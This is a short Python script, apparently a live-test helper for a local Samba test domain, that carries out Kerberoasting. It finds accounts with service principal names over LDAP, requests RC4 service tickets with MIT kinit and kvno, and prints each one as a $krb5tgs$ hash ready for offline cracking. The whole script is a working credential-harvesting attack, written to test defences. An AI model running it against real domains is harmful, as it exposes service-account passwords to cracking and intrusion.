"""What an intruder with any domain account does to find and roast service accounts.

1. An LDAP search (ldap3) for user accounts that have a service principal name.
2. A TGT for the intruder's own account (MIT Kerberos `kinit`).
3. A service ticket for each account found: a TGS-REQ sent by MIT Kerberos `kvno`, asking for RC4 first, as
   roasting tools do. (impacket's own TGS-REQ carries no authenticator checksum, which Samba's KDC refuses with
   KRB_AP_ERR_INAPP_CKSUM, so the request is MIT's and impacket only reads the ticket afterwards.)
4. The ticket out of the credential cache (impacket), in the form password crackers read (`$krb5tgs$...`).

Prints one JSON line per account: its name, its SPN, the ticket's encryption type and the crackable form.

    python /roast.py <realm> <user>      # the user's password is read from the PASSWORD variable

For the local test domain of tests/live/compose.yaml only.
"""
import json
import os
import ssl
import subprocess
import sys
from binascii import hexlify

import ldap3
from impacket.krb5.asn1 import Ticket
from impacket.krb5.ccache import CCache
from pyasn1.codec.der import decoder

realm, user = sys.argv[1:3]
password, kdc, cache = os.environ["PASSWORD"], "dfv-samba", "/tmp/intruder.ccache"
base = ",".join(f"DC={part}" for part in realm.lower().split("."))
directory = ldap3.Connection(ldap3.Server(kdc, port=636, use_ssl=True, tls=ldap3.Tls(validate=ssl.CERT_NONE)),
                             user=f"{user}@{realm}", password=password, auto_bind=True)
directory.search(base, "(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*)(!(sAMAccountName=krbtgt)))",
                 attributes=["sAMAccountName", "servicePrincipalName"])
accounts = [(str(entry.sAMAccountName), str(entry.servicePrincipalName.values[0])) for entry in directory.entries]

if os.path.exists(cache):
    os.remove(cache)
subprocess.run(["kinit", f"{user}@{realm}"], input=password.encode() + b"\n", check=True, capture_output=True)
for account, spn in accounts:
    asked = subprocess.run(["kvno", "-e", "arcfour-hmac", f"{spn}@{realm}"], capture_output=True)
    if asked.returncode:  # The KDC holds no RC4 key for the account: take what it offers.
        subprocess.run(["kvno", f"{spn}@{realm}"], check=True, capture_output=True)
    held = CCache.loadFile(cache)
    credential = next(c for c in held.credentials if spn.lower() in c["server"].prettyPrint().decode().lower())
    part = decoder.decode(credential.ticket["data"], asn1Spec=Ticket())[0]["enc-part"]
    etype, data = int(part["etype"]), part["cipher"].asOctets()
    if etype == 23:  # RC4-HMAC: the checksum leads.
        crackable = f"$krb5tgs$23$*{account}${realm}${spn}*${hexlify(data[:16]).decode()}${hexlify(data[16:]).decode()}"
    else:  # AES: the checksum trails.
        crackable = (f"$krb5tgs${etype}${account}${realm}$*{spn}*${hexlify(data[-12:]).decode()}"
                     f"${hexlify(data[:-12]).decode()}")
    print(json.dumps({"account": account, "spn": spn, "etype": etype, "ticket": crackable}))
